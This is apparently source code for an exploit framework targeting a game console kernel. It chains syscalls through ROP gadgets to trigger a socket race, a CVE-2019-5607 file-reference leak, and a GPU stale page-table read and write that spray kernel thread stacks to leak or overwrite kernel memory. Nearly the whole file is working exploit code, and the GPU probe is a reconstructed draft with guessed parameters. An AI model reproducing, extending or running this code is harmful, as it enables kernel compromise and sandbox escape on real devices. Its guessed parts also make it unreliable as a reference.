      var cstop = (A.spec.cstop !== undefined) ? Math.min(A.spec.cstop, aseq.length) : aseq.length;
      var ca = mkChild(aseq.slice(0, cstop));
      var cb = mkChild(bseq);
      var cc = A.spec.race2 ? mkChild(cseq) : null;
      A.push(A.syscall(455, [ca.param, 0x68])); // child A: the sequence
      A.push(A.syscall(455, [cb.param, 0x68])); // child B: re-reads RES 1.2s later
      if (cc) A.push(A.syscall(455, [cc.param, 0x68])); // child C: alive-after-race
      if (parentWait > 0) A.push(A.syscall(240, [wts, 0])); // parent waits
      if (A.spec.plisten) A.push(A.syscall(106, [B, A.spec.backlog || 1]));   // listen in main
      A.push(A.syscall(20, []));              // getpid: chain-end marker
      A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 }, res: { ptr: RES, size: 0x100 },
        ctidA: { ptr: ca.ctid, size: 8 }, ctidB: { ptr: cb.ctid, size: 8 } };
    } else if (A.spec && A.spec.stage === 'markers') {
      // Live-visibility bisect over the marker channel (the PC connector is
      // the peer of fd B): run N calls and write a marker after each one.
      // The last marker the connector prints names the last call that ran, so
      // the next call is what kills the renderer (or, if all N arrive and
      // POC_DUMP still does not, the dump path itself is broken).
      var nm = (A.spec && A.spec.calls) ? A.spec.calls : 8;
      for (var mi = 0; mi < nm; mi++) {
        var mkb = A.malloc(16);
        A.zero(mkb, 16);
        A.write8(mkb, 77);
        A.write8(mkb + 1, 75);
        A.write8(mkb + 2, mi);
        A.write64(mkb + 8, 0x100 + mi);
        A.push(A.syscall(20, []));          // getpid
        A.push(A.syscall(4, [B, mkb, 16])); // marker: call mi executed
      }
      A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 } };
    } else {
      A.push(A.syscall(134, [B, 2]));  // shutdown(8, SHUT_RDWR)
      A.push(A.syscall(106, [B, 1]));  // listen(8) after disconnect
      A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 } };
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
  },

  // ---------------------------------------------------------------
  // Return-channel bisect: N getpid calls (always return) with an
  // optional nanosleep in the middle. Used to find the point at which
  // the POC result dump stops arriving (chain length vs blocking call),
  // which currently truncates every sleep-bearing kernel probe.
  dump_bisect: function (A) {
    var n = (A.spec && A.spec.calls) ? A.spec.calls : 6;
    var slp = (A.spec && A.spec.sleep) ? A.spec.sleep : 0;
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, slp);
    A.write64(ts + 8, 0);
    A.meta.probe_start = A.callsLen() + 1;
    for (var di = 0; di < n; di++) {
      A.push(A.syscall(20, []));                  // getpid
      if (slp && di === Math.floor(n / 2)) A.push(A.syscall(240, [ts, 0]));
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
  },

  // ---------------------------------------------------------------
  // Accept a connection that THIS PC initiates, to obtain a connected
  // TCP socket without calling connect() (the sandbox blocks connect).
  // Chain: socket(5), bind 0.0.0.0:0x8421, listen, accept (blocks until the
  // host connects), then shutdown(accepted) + listen(accepted).
  // The accepted fd is deterministic: only fd 5 is open, so accept -> 6.
  tcp_accept: function (A) {
    var PORT = (A.spec && A.spec.port) ? A.spec.port : 0x8421;
    var sa = A.malloc(16);
    A.zero(sa, 16);
    A.write8(sa, 16);
    A.write8(sa + 1, 2);            // AF_INET
    A.write8(sa + 2, (PORT >> 8) & 0xff);
    A.write8(sa + 3, PORT & 0xff);
    A.write8(sa + 4, 0);            // 0.0.0.0
    var seq = [
      A.syscall(97, [2, 1, 0]),     // socket -> 5
      A.syscall(104, [5, sa, 16]),  // bind 0.0.0.0:0x8421
      A.syscall(106, [5, 4]),       // listen backlog 4
      A.syscall(30, [5, 0, 0]),     // accept -> 6 (blocks until the PC connects)
      A.syscall(134, [6, 2]),       // shutdown accepted socket
      A.syscall(106, [6, 1])        // listen after disconnect
    ];
    var n = (A.spec && A.spec.calls) ? A.spec.calls : seq.length;
    A.meta.probe_start = A.callsLen() + 1;
    for (var i = 0; i < n && i < seq.length; i++) A.push(seq[i]);
    if (A.spec && A.spec.stage === 'race') {
      var T = native_context.targets;
      var ts = A.malloc(16);
      A.zero(ts, 16);
      A.write64(ts, 2);
      A.write64(ts + 8, 0);
      var STACK = 0x1000;
      var stack = A.malloc(STACK);
      A.zero(stack, STACK);
      var L = stack + STACK - 0x60;
      for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
      var q = 0;
      var em = function (v) { A.write64(L + q, v); q += 8; };
      em(T.pop_rax); em(106);           // listen(
      em(T.pop_rdi); em(6);             //   connected fd
      em(T.pop_rsi); em(1);             //   backlog
      em(T.syscall_wrapper);
      em(T.pop_rsp); em(L);             // loop
      var param = A.malloc(0x68);
      A.zero(param, 0x68);
      A.write64(param, T.pop_rsp);
      A.write64(param + 16, stack);
      A.write64(param + 24, STACK);
      var ctid = A.malloc(8);
      A.zero(ctid, 8);
      A.write64(param + 48, ctid);
      A.push(A.syscall(455, [param, 0x68])); // child loops listen(6)
      A.push(A.syscall(134, [6, 2]));        // parent shutdown(6) - the race
      A.push(A.syscall(240, [ts, 0]));       // settle
      A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 }, ctid: { ptr: ctid, size: 8 } };
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
  },

  // ---------------------------------------------------------------
  // Recorder channel: a CHILD thread accepts a connection from the PC
  // and writes a stage marker to it, while the main chain stays free.
  // This gives observations even when the main chain wedges, and settles
  // whether accept() really returns for an inbound PC connection.
  // Main: socket(5), bind 0.0.0.0:PORT, listen. Child: accept(5)->6,
  // then loop write(6, marker, 8). PC connects and reads.
  recorder: function (A) {
    var PORT = (A.spec && A.spec.port) ? A.spec.port : 0x8423;
    var T = native_context.targets;
    var sa = A.malloc(16);
    A.zero(sa, 16);
    A.write8(sa, 16);
    A.write8(sa + 1, 2);
    A.write8(sa + 2, (PORT >> 8) & 0xff);
    A.write8(sa + 3, PORT & 0xff);
    var marker = A.malloc(16);
    A.write_string(marker, 'RECORDER');
    var ts = A.malloc(16);
    A.zero(ts, 16);
    A.write64(ts, 3);
    A.write64(ts + 8, 0);
    var STACK = 0x1000;
    var stack = A.malloc(STACK);
    A.zero(stack, STACK);
    var L = stack + STACK - 0x60;
    for (var j = 0; j < STACK; j += 8) A.write64(stack + j, L);
    var q = 0;
    var em = function (v) { A.write64(L + q, v); q += 8; };
    em(T.pop_rax); em(30);              // accept(
    em(T.pop_rdi); em(5);
    em(T.pop_rsi); em(0);
    em(T.pop_rdx); em(0);
    em(T.syscall_wrapper);
    var write_at = q;
    em(T.pop_rax); em(4);               // write(
    em(T.pop_rdi); em(6);               //   accepted fd
    em(T.pop_rsi); em(marker);          //   marker
    em(T.pop_rdx); em(8);
    em(T.syscall_wrapper);
    em(T.pop_rsp); em(L + write_at);    // loop writing
    var param = A.malloc(0x68);
    A.zero(param, 0x68);
    A.write64(param, T.pop_rsp);
    A.write64(param + 16, stack);
    A.write64(param + 24, STACK);
    var ctid = A.malloc(8);
    A.zero(ctid, 8);
    A.write64(param + 48, ctid);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(97, [2, 1, 0]));     // socket -> 5
    A.push(A.syscall(104, [5, sa, 16]));  // bind 0.0.0.0
    A.push(A.syscall(106, [5, 4]));       // listen
    A.push(A.syscall(455, [param, 0x68]));// recorder child
    A.push(A.syscall(240, [ts, 0]));      // park 3 s
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 }, marker: { ptr: marker, size: 0x10 }, ctid: { ptr: ctid, size: 8 } };
  },

  // ---------------------------------------------------------------
  // SCM_RIGHTS fd passing prerequisite for the CVE-2019-5607 f_count leak.
  // socketpair(135) -> 5,6 (deterministic in a fresh process); sendmsg(28)
  // with a SCM_RIGHTS cmsg carrying fd 1; recvmsg(27) on the peer. If the
  // received fd appears in the control buffer, fd passing works and the
  // leak trigger is worth building. If the sandbox filters cmsgs, the lead
  // dies here.
  scm_rights: function (A) {
    var sv = A.malloc(8);
    A.zero(sv, 8);
    var data = A.malloc(8);
    A.write_string(data, 'X');
    var iov = A.malloc(16);
    A.zero(iov, 16);
    A.write64(iov, data);
    A.write64(iov + 8, 1);
    var cmsg = A.malloc(0x40);
    A.zero(cmsg, 0x20);
    A.write32(cmsg, 0x14);        // cmsg_len = CMSG_LEN(4)
    A.write32(cmsg + 4, 0xffff);  // SOL_SOCKET
    A.write32(cmsg + 8, 1);       // SCM_RIGHTS
    A.write32(cmsg + 16, 1);      // pass fd 1 (CMSG_DATA = cm + 16 on this ABI)
    var msg = A.malloc(0x38);
    A.zero(msg, 0x38);
    A.write64(msg + 16, iov);
    A.write64(msg + 24, 1);
    A.write64(msg + 32, cmsg);
    A.write64(msg + 40, 0x14);
    var rbuf = A.malloc(8);
    A.zero(rbuf, 8);
    var riov = A.malloc(16);
    A.zero(riov, 16);
    A.write64(riov, rbuf);
    A.write64(riov + 8, 1);
    var rcmsg = A.malloc(0x20);
    A.zero(rcmsg, 0x20);
    var rmsg = A.malloc(0x38);
    A.zero(rmsg, 0x38);
    A.write64(rmsg + 16, riov);
    A.write64(rmsg + 24, 1);
    A.write64(rmsg + 32, rcmsg);
    A.write64(rmsg + 40, 0x20);
    A.meta.probe_start = A.callsLen() + 1;
    if (A.spec && (A.spec.mode === 'leak' || A.spec.mode === 'leak2')) {
      // CVE-2019-5607 leak positive test: pass a bound TCP socket's fd in a
      // sendmsg whose control buffer has a valid SCM_RIGHTS cmsg followed by a
      // malformed one, then close the fd and try to re-bind the same port.
      var sa = A.malloc(16);
      A.zero(sa, 16);
      A.write8(sa, 16);
      A.write8(sa + 1, 2);
      A.write8(sa + 2, 0x84);
      A.write8(sa + 3, 0x31);
      A.write8(sa + 4, 127);
      A.write8(sa + 7, 1);
      A.write32(cmsg + 16, 9);      // pass the TCP socket fd (CMSG_DATA = cm + 16)
      if (A.spec.mode === 'leak2') {
        A.write32(cmsg + 20, 0x40000000); // second fd invalid -> error after fhold(9)
        A.write32(cmsg, 0x18);            // cmsg_len = CMSG_LEN(8)
        A.write64(msg + 40, 0x18);
      } else {
        A.write32(cmsg + 0x18, 2);    // second cmsg: bogus len -> error after internalize
        A.write32(cmsg + 0x1c, 0xffff);
        A.write32(cmsg + 0x20, 1);
        A.write64(msg + 40, 0x30);
      }
      A.push(A.syscall(135, [1, 1, 0, sv])); // socketpair first -> 5,8 (measured)
      A.push(A.syscall(97, [2, 1, 0]));      // socket -> 9
      A.push(A.syscall(104, [9, sa, 16]));   // bind 127.0.0.1:0x8431
      A.push(A.syscall(28, [5, msg, 0]));    // sendmsg on 5 with SCM_RIGHTS[9]
      A.push(A.syscall(6, [9]));             // close the TCP fd
      A.push(A.syscall(97, [2, 1, 0]));      // socket -> 9 again
      A.push(A.syscall(104, [9, sa, 16]));   // re-bind: 0 = freed, -1 = leaked
      A.meta.probe_count = 7;
      A.meta.probe_bufs = { sa: { ptr: sa, size: 0x10 }, sv: { ptr: sv, size: 8 } };
      return;
    }
    A.push(A.syscall(135, [1, 1, 0, sv]));       // socketpair(AF_UNIX, STREAM)
    A.push(A.syscall(28, [5, msg, 0]));          // sendmsg(fd 5, SCM_RIGHTS fd 1)
    A.push(A.syscall(27, [6, rmsg, 0]));         // recvmsg(fd 6)
    A.meta.probe_count = 3;
    A.meta.probe_bufs = {
      sv: { ptr: sv, size: 8 },
      rcmsg: { ptr: rcmsg, size: 0x20 },
      rbuf: { ptr: rbuf, size: 8 }
    };
  },

  // ---------------------------------------------------------------
  // SA-26:83 (CVE-2026-127751): shutdown(2)/listen(2) race on UNIX
  // sockets. Same class as SA-26:102 but on a socket type we can
  // create deterministically (socketpair -> 5, 8, measured).
  //
  // Sequential first arm, no threads: can listen(2) convert a unix
  // socket after shutdown, as on TCP? Each return is a PROBE_CALL slot:
  //   socketpair, shutdown(5,SHUT_WR), listen(5), shutdown(5,SHUT_RDWR),
  //   listen(5), write(8), read(5), getpid, close(5), close(8)
  // A listen return of 0 = the pre-fix state check passes; a later
  // panic/hang on the read/write side is the corruption.
  //
  // spec: { "how": "wr"|"rdwr" (default both gates in one chain) }
  unix_shutdown_listen: function (A) {
    var sv = A.malloc(8);
    A.zero(sv, 8);
    var wbuf = A.malloc(16);
    A.zero(wbuf, 16);
    A.write8(wbuf, 0x55);
    A.write8(wbuf + 1, 0xaa);
    var rbuf = A.malloc(16);
    A.zero(rbuf, 16);
    var usin = A.malloc(16);
    A.zero(usin, 16);
    A.write8(usin, 16);
    A.write8(usin + 1, 2);
    A.write8(usin + 2, (33901 >> 8) & 0xff);
    A.write8(usin + 3, 33901 & 0xff);
    A.write8(usin + 4, 192); A.write8(usin + 5, 168); A.write8(usin + 6, 1); A.write8(usin + 7, 219);
    var rec = A.malloc(16);
    A.zero(rec, 16);
    var mark = function (tag) {
      A.write64(rec, tag);
      A.write64(rec + 8, tag);
      A.push(A.syscall(133, [9, rec, 16, 0, usin, 16]));  // sendto(udp fd 9)
    };
    A.meta.probe_start = A.callsLen() + 1;
    var uq = [
      A.syscall(135, [1, 1, 0, sv]),          // socketpair(AF_UNIX, SOCK_STREAM) -> 5, 8
      A.syscall(97, [2, 2, 0]),               // UDP oracle socket -> 9
      A.syscall(4, [8, wbuf, 16]),            // peer write while the pair is connected (no SIGPIPE)
      A.syscall(134, [5, 1]),                 // shutdown(5, SHUT_WR)
      A.syscall(106, [5, 1]),                 // listen(5, 1)   <- gate after SHUT_WR
      A.syscall(134, [5, 2]),                 // shutdown(5, SHUT_RDWR)
      A.syscall(106, [5, 1]),                 // listen(5, 1)   <- gate after SHUT_RDWR
      A.syscall(29, [5, rbuf, 16, 0x80])      // recvfrom(5, MSG_DONTWAIT): never blocks
    ];
    var usteps = (A.spec && A.spec.steps) ? Math.min(A.spec.steps, uq.length) : uq.length;
    for (var ui = 0; ui < usteps; ui++) {
      if (ui >= 2) mark(ui);                 // tag = index of the call about to run
      A.push(uq[ui]);
    }
    A.push(A.syscall(20, []));               // getpid: chain-end marker
    if (!(A.spec && A.spec.noclose)) {
      if (usteps >= 2) mark(8);               // marker before close(5)
      A.push(A.syscall(6, [5]));
      if (usteps >= 2) mark(9);               // marker before close(8)
      A.push(A.syscall(6, [8]));
    }
    A.meta.probe_count = A.callsLen() - A.meta.probe_start + 1;
    A.meta.probe_bufs = { sv: { ptr: sv, size: 8 }, rbuf: { ptr: rbuf, size: 16 } };
  },

  ipmi_create: function (A) {
    var param = A.malloc(0x40);
    var cid = A.malloc(0x40);
    A.zero(param, 0x40);
    A.zero(cid, 0x40);
    A.write_string(param, 'aggr_ipmi');
    A.write32(cid, 0x7fffffff);            // nonzero sentinel
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(622, [2, param, 0x40, cid, 0x40, 0]));
    A.meta.probe_count = 1;
    A.meta.probe_bufs = { cid: { ptr: cid, size: 0x20 } };
  },

  // create then disconnect (cmd 0x520). The create out-buffer is aliased as the
  // disconnect in-buffer, so client_id flows create -> disconnect in-chain.
  ipmi_create_disconnect: function (A) {
    var param = A.malloc(0x40);
    var cid = A.malloc(0x40);
    var out = A.malloc(0x40);
    A.zero(param, 0x40); A.zero(cid, 0x40); A.zero(out, 0x40);
    A.write_string(param, 'aggr_ipmi');
    A.write32(cid, 0x7fffffff);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(622, [2, param, 0x40, cid, 0x40, 0]));
    A.push(A.syscall(622, [0x520, cid, 0x40, out, 0x40, 0]));
    A.meta.probe_count = 2;
    A.meta.probe_bufs = { cid: { ptr: cid, size: 0x20 }, out: { ptr: out, size: 0x20 } };
  },

  // create then destroy (cmd 3), same id aliasing. destroy frees the client.
  ipmi_destroy: function (A) {
    var param = A.malloc(0x40);
    var cid = A.malloc(0x40);
    A.zero(param, 0x40); A.zero(cid, 0x40);
    A.write_string(param, 'aggr_ipmi');
    A.write32(cid, 0x7fffffff);
    A.meta.probe_start = A.callsLen() + 1;
    A.push(A.syscall(622, [2, param, 0x40, cid, 0x40, 0]));
    A.push(A.syscall(622, [3, cid, 0x40, 0, 0, 0]));
    A.meta.probe_count = 2;
    A.meta.probe_bufs = { cid: { ptr: cid, size: 0x20 } };
  },

  // namedobj create spray (syscall 557). spec.count overrides the default 8.
  namedobj_create: function (A) {
    var n = (A.spec && A.spec.count) ? A.spec.count : 8;
    var namebuf = A.malloc(0x20);
    A.zero(namebuf, 0x20);
    A.write_string(namebuf, 'aggr_probe');
    A.meta.probe_start = A.callsLen() + 1;
    for (var i = 0; i < n; i++) {
      A.push(A.syscall(557, [namebuf, 0x5150000000000000n + BigInt(i), 0]));
    }
    A.meta.probe_count = n;
  },

  // Arbitrary scalar-argument syscall sweep, driven by AGGR_PROBE_SPEC:
  //   { "calls": [ { "sys": 202, "args": [0, 2, 0, 0, 0, 0] },
  //                { "sys": 97,  "args": ["0x1c", 2, 0] } ] }
  // String args are parsed as BigInt (for 64-bit constants); numeric args are
  // passed as JS numbers. Pointer args should be 0 here (reachability sweep);
  // use a dedicated probe when a real buffer is needed.
  syscall_scalar: function (A) {
    var calls = (A.spec && A.spec.calls) || [];
    var conv = function (v) {
      if (typeof v === 'string') return BigInt(v);
      return v;
    };
    A.meta.probe_start = A.callsLen() + 1;
    for (var i = 0; i < calls.length; i++) {
      var raw = calls[i].args || [];
      var args = [];
      for (var j = 0; j < raw.length; j++) args.push(conv(raw[j]));
      A.push(A.syscall(calls[i].sys, args));
    }
    A.meta.probe_count = calls.length;
  },

  // Declarative multi-call batch: many probes in ONE pivot. This is the fast
  // path - the console only gives one clean pivot per boot, so pack as many
  // independent calls as possible and read every return slot at once.
  //
  // AGGR_PROBE_SPEC = {
  //   "calls": [
  //     { "group": "ipmi_create", "sys": 622,
  //       "args": [2, "@str:param:64:aggr_ipmi", 64, "@buf:cid:64", 64, 0] },
  //     { "group": "ipmi_close",  "sys": 622,
  //       "args": ["0x520", "@ref:cid", 64, "@buf:out:64", 64, 0] }
  //   ]
  // }
  //
  // Arg encodings:
  //   number            -> passed as-is
  //   "0x...."          -> BigInt scalar (64-bit)
  //   "@buf:NAME:SIZE"  -> allocate zeroed SIZE-byte buffer, record it
  //   "@str:NAME:SIZE:TEXT" -> allocate SIZE, write TEXT at 0, record
  //   "@u32:NAME:VALUE" -> allocate 4, write32 VALUE (dec or 0x..), record
  //   "@u64:NAME:VALUE" -> allocate 8, write64 BigInt(VALUE), record
  //   "@ref:NAME"       -> pointer to an earlier @buf/@str/@u32/@u64 buffer
  // Buffers are hexdumped post-pivot as PROBE_BUF; calls as PROBE_CALL|group=.
  batch: function (A) {
    var spec = A.spec || {};
    var calls = spec.calls || [];
    var bufs = {};
    var groups = [];
    var firstSlot = A.callsLen() + 1;
    var total = 0;

    var alloc = function (name, size) {
      var p = A.malloc(size);
      A.zero(p, size);
      bufs[name] = { ptr: p, size: size };
      return p;
    };
    var resolve = function (a) {
      if (typeof a === 'number') return a;
      if (typeof a === 'string') {
        if (a.indexOf('@buf:') === 0) {
          var q = a.split(':');
          return alloc(q[1], parseInt(q[2], 10) || 0x40);
        }
        if (a.indexOf('@bufs:') === 0) {
          // buffer seeded with a u32 at offset 0 (e.g. nonzero client_id guard)
          var qs = a.split(':');
          var ps = alloc(qs[1], parseInt(qs[2], 10) || 0x40);
          A.write32(ps, parseInt(qs[3], 0));
          return ps;
        }
        if (a.indexOf('@bufx:') === 0) {
          // buffer filled 0xAA so an under-write/over-read by the kernel is visible
          var qx = a.split(':');
          var xsz = parseInt(qx[2], 10) || 0x40;
          var px = alloc(qx[1], xsz);
          for (var xi = 0; xi < xsz; xi++) A.write8(px + xi, 0xAA);
          return px;
        }
        if (a.indexOf('@mib:') === 0) {
          // sysctl name: two u32 (ctl, index) at offsets 0 and 4
          var qm = a.split(':');
          var pm = alloc(qm[1], 8);
          A.write32(pm, parseInt(qm[2], 0));
          A.write32(pm + 4, parseInt(qm[3], 0));
          return pm;
        }
        if (a.indexOf('@len64:') === 0) {
          // 64-bit length/value pointer, e.g. sysctl oldlenp
          var ql = a.split(':');
          var pl = alloc(ql[1], 8);
          A.write64(pl, BigInt(ql[2]));
          return pl;
        }
        if (a.indexOf('@str:') === 0) {
          var q2 = a.split(':');
          var p2 = alloc(q2[1], parseInt(q2[2], 10) || 0x40);
          A.write_string(p2, q2.slice(3).join(':'));
          return p2;
        }
        if (a.indexOf('@u32:') === 0) {
          var q3 = a.split(':');
          var p3 = alloc(q3[1], 4);
          A.write32(p3, parseInt(q3[2], 0));
          return p3;
        }
        if (a.indexOf('@u64:') === 0) {
          var q4 = a.split(':');
          var p4 = alloc(q4[1], 8);
          A.write64(p4, BigInt(q4[2]));
          return p4;
        }
        if (a.indexOf('@ref:') === 0) {
          var rn = a.slice(5);
          return bufs[rn] ? bufs[rn].ptr : 0;
        }
        return BigInt(a);
      }
      return a;
    };

    for (var i = 0; i < calls.length; i++) {
      var c = calls[i];
      var raw = c.args || [];
      var args = [];
      for (var j = 0; j < raw.length; j++) args.push(resolve(raw[j]));
      var slot = A.callsLen() + 1;
      A.push(A.syscall(c.sys, args));
      total++;
      var gname = c.group || 'batch';
      var last = groups.length ? groups[groups.length - 1] : null;
      if (last && last.name === gname) last.count++;
      else groups.push({ name: gname, start: slot, count: 1 });
    }

    A.meta.probe_groups = groups;
    A.meta.probe_start = firstSlot;
    A.meta.probe_count = total;
    A.meta.probe_bufs = bufs;
  }
};

/*
 * GPU stale-PTE kernel read - reconstructed draft (2026-12-16).
 *
 * Rebuilt from the write-up only:
 *   PS5-14.00-research/findings/ps5-14.00-kernel-read.md
 * The original probe source does not exist anywhere in the workspace, git
 * history or Downloads (checked in the previous session).
 *
 * This file defines ONE probe in the AGGR_PROBES style (see probes.js for the
 * A.* contract). It is a separate object so it can be reviewed on its own;
 * to use it, merge the property into AGGR_PROBES:
 *
 *   AGGR_PROBES.gpu_stale_read = AGGR_PROBES_GPU.gpu_stale_read;
 *
 * Everything runs inside the ONE-pivot linear ROP chain. No JS writes happen
 * outside the stage arena: every byte that must land in another mapping is
 * written by a syscall (write(2) into a shm object, read(2) back out of a pipe).
 *
 * Sequence (write-up section 2.2), with the syscall numbers recorded in
 * KERNEL_RW_STRATEGY_2026-12-15.md:
 *
 *   1. shm_open(SHM_ANON) + ftruncate(N*16 KiB) + fill the object with PAT
 *   2. mmap FILL  (MAP_SHARED)   - documented fill mapping
 *      mmap P     (MAP_PRIVATE, PROT_READ|PROT_GPU_READ) - the victim
 *   3. mlock(P)                 - entry becomes USER_WIRED
 *      mprotect(P, + CPU write) - COW clone: unwires the old pages, GPU PTEs
 *                                 are NOT refreshed because (old^new)&0x30 == 0
 *   4. ftruncate(fd, 0)         - the old pages are freed to container 0
 *      (optional) mprotect(P, + PROT_GPU_WRITE) - LATEGPUW: attribute-only
 *                                 rewrite of the stale PTEs (write path only)
 *   5. thr_new threads parked in blocking select() - reclaim the freed pages
 *      with kernel thread stacks
 *   6. ioctl(/dev/gc, 0xc0108102, {0,1,&ib}) with ib = {0xc0023f00, CMD, 7}
 *      and CMD = PM4 DMA_DATA packet  P -> DST, 0x4000 bytes
 *   7. copy DST back into the stage through a pipe, so the generic probe hook
 *      can hexdump it as PROBE_BUF entries (the hook only reads the stage).
 *
 * Read-path miss is harmless: PAT is returned when nothing reclaimed.
 *
 * spec (all optional):
 *   { "mode": "full"|"map",     // "map" stops after the mprotect (safe check
 *                              // of addresses and fd numbers, no free/submit)
 *     "kids": 8,               // thr_new spray count (stage-limited, see notes)
 *     "stack_size": 4096,      // per-child user stack
 *     "settle_ms": 50,         // sleep after the spray
 *     "gpu_wait_ms": 100,      // sleep after the ioctl before reading DST
 *     "write_path": false,     // add the LATEGPUW attr-only GPU_WRITE mprotect
 *     "fd_shm": 5, "fd_cmd": 6, "fd_gc": 5, "fd_pipe": 7 }
 */

var AGGR_PROBES_GPU = {
  gpu_stale_read: function (A) {
    var s = A.spec || {};
    var T = native_context.targets;

    // ---------- fixed VAs and sizes (DOCUMENTED, write-up 3.1 / 8) ----------
    var P    = 0x600100000;   // victim mapping, 4 pages
    var DST  = 0x600010000;   // GPU DMA readback destination
    var CMD  = 0x600000000;   // GPU command buffer (IB content fetched by the CP)
    var FILL = 0x600200000;   // shared fill mapping of the victim shm object
    var SZ   = 0x4000;        // 4 pages

    // ---------- protection and mapping flags ----------
    var PROT_R = 0x1, PROT_W = 0x2, GPU_R = 0x10, GPU_W = 0x20;
    var MAP_SHARED = 0x1, MAP_PRIVATE = 0x2, MAP_ANON = 0x1000;

    // ---------- syscall numbers (13.60 sysent names) ----------
    var S_read = 3, S_write = 4, S_open = 5, S_close = 6, S_pipe = 42, S_ioctl = 54,
        S_munmap = 73, S_mprotect = 74, S_select = 93, S_mlock = 203, S_nanosleep = 240,
        S_thr_new = 455, S_mmap = 477, S_ftruncate = 480, S_shm_open = 482,
        S_setrlimit = 195, S_kqueue = 362;

    // ---------- fd map ----------
    // GUESS: at probe start the lowest free fd is 5 (the KASLR block closes
    // its socket). Order below: victim shm = 5, CMD shm = 6 (opened before the
    // victim fd is closed), /dev/gc = 5 after close(5), pipe = 7/8.
    // Every return is dumped as PROBE_CALL; fix the spec after the first run.
    // In 'dmem_cmd' mode the CMD buffer is a /dev/dmem0 mapping instead (the
    // shm block is skipped): dmem fd 5, pipe 8/9, /dev/gc 10.
    var mode = s.mode || 'full';
    var isDmem = (mode === 'dmem_cmd');
    var isVaRead = !!s.va_read;
    var warmup = !!s.warmup;
    var kwrite = !!s.kwrite;
    // KASLR block's over-read reply buffer (set by the aggressive payload
    // before this probe runs). The VA-read arm copies a leaked kernel
    // pointer out of it at runtime.
    var REPLY = (A.meta && A.meta.reply) ? A.meta.reply : 0;
    var SHM_FD = (s.fd_shm  !== undefined) ? s.fd_shm  : 5;
    var CMD_FD = (s.fd_cmd  !== undefined) ? s.fd_cmd  : ((warmup || kwrite) ? 9 : 8);
    var DMEM_FD = (s.fd_dmem !== undefined) ? s.fd_dmem : 8;  // measured: /dev/dmem0 -> 8
    var GC_FD  = (s.fd_gc   !== undefined) ? s.fd_gc   : (isDmem ? 28 : ((warmup || kwrite) ? 8 : 5));
    var PIPE_R = (s.fd_pipe !== undefined) ? s.fd_pipe : (isDmem ? 5 : ((warmup || kwrite) ? 10 : 9));
    var PIPE_W = (s.fd_pipe_w !== undefined) ? s.fd_pipe_w : PIPE_R + 1;

    var lo = function (v) { return v % 4294967296; };
    var hi = function (v) { return Math.floor(v / 4294967296); };

    // ---------- stage buffers ----------
    // PAT sentinel: one page, written 4x into the shm object.
    // In 'dma' self-test mode the source page is a live shm mapping filled
    // with 0x5a: if the packet executes, DST reads back 0x5a. No stale PTE,
    // no free, no spray.
    var isDma = (mode === 'dma' || mode === 'pm4_write' || isDmem);
    var PAT = isDma ? 0x5a5a5a5a5a5a5a5an : 0x4141414141414141n;
    var PATBUF = A.malloc(0x1000);
    for (var pz = 0; pz < 0x1000; pz += 8) A.write64(PATBUF + pz, PAT);

    // PM4 packet: either the DMA_DATA read (7 dwords) or, with ib_nop, a
    // block of the driver's own NOP (0x80000000) to prove IB execution with
    // no DMA address that could fault.
    var PM4 = A.malloc(0x40); A.zero(PM4, 0x40);
    var DMALEN = (s.dma_len !== undefined) ? s.dma_len : SZ;
    var IB_DWORDS = 7;
    if (s.ib_nop) {
      IB_DWORDS = 8;
      for (var nz = 0; nz < IB_DWORDS; nz++) A.write32(PM4 + nz * 4, 0x80000000);
    } else if (mode === 'pm4_write') {
      // WRITE_DATA (op 0x37), memory destination - the form the corpus
      // executed on hardware: {hdr, ctrl=0x200 (dst_sel=2), addr_lo, addr_hi,
      // value}, 5 dwords.
      IB_DWORDS = 5;
      A.write32(PM4 + 0x00, 0xC0033700);          // pm4_type3_header(0x37, 4)
      A.write32(PM4 + 0x04, 0x00000200);          // dst_sel=2 (memory)
      A.write32(PM4 + 0x08, lo(DST));
      A.write32(PM4 + 0x0c, hi(DST));
      A.write32(PM4 + 0x10, 0xdeadbeef);          // marker written by the GPU
    } else {
      // Header from the working builder in
      // ps5-freebsd-loader-main/source/gpu.c: it encodes count-1, not count:
      //   ((3) << 30) | ((count-1) << 16) | (opcode << 8)
      // DMA_DATA opcode 0x50, count 6 -> 0xC0055000 (not 0xC0065000).
      A.write32(PM4 + 0x00, 0xC0055000);          // pm4_type3_header(0x50, 6)
    A.write32(PM4 + 0x04, 0x8C00C000);          // dma_data_header()
    var SRC0 = isVaRead ? DST : P;              // safe default if the runtime patch fails
    A.write32(PM4 + 0x08, lo(SRC0));            // src lo
    A.write32(PM4 + 0x0c, hi(SRC0));            // src hi
    A.write32(PM4 + 0x10, lo(DST));             // dst lo
    A.write32(PM4 + 0x14, hi(DST));             // dst hi
      A.write32(PM4 + 0x18, DMALEN & 0x1FFFFF);   // byte count (loader masks 0x1FFFFF)
      // NOTE: the write-up says "header = pm4_type3_header(...) combined with
      // dma_data_header() = 0x8c00c000". Here the header and the control dword
      // are the first two dwords (the only layout that gives 7 dwords total,
      // matching the IB size "7"). If the CP rejects it, try
      // PM4[0] = 0xC0065000 | 0x8C00C000 and shift the rest.
    }

    // Second packet, aimed at the stale PTE itself: WRITE_DATA (memory form)
    // writing 0xdeadbeef at P. Used only by the kwrite test. With
    // spec.kwrite_target = 'dst' it aims at DST instead - a control that
    // checks whether the second IB executes at all.
    var KWT = (s.kwrite_target === 'dst') ? DST : P;
    var PM4W = A.malloc(0x40); A.zero(PM4W, 0x40);
    A.write32(PM4W + 0x00, 0xC0033700);
    A.write32(PM4W + 0x04, 0x00000200);
    A.write32(PM4W + 0x08, lo(KWT));
    A.write32(PM4W + 0x0c, hi(KWT));
    A.write32(PM4W + 0x10, 0xdeadbeef);

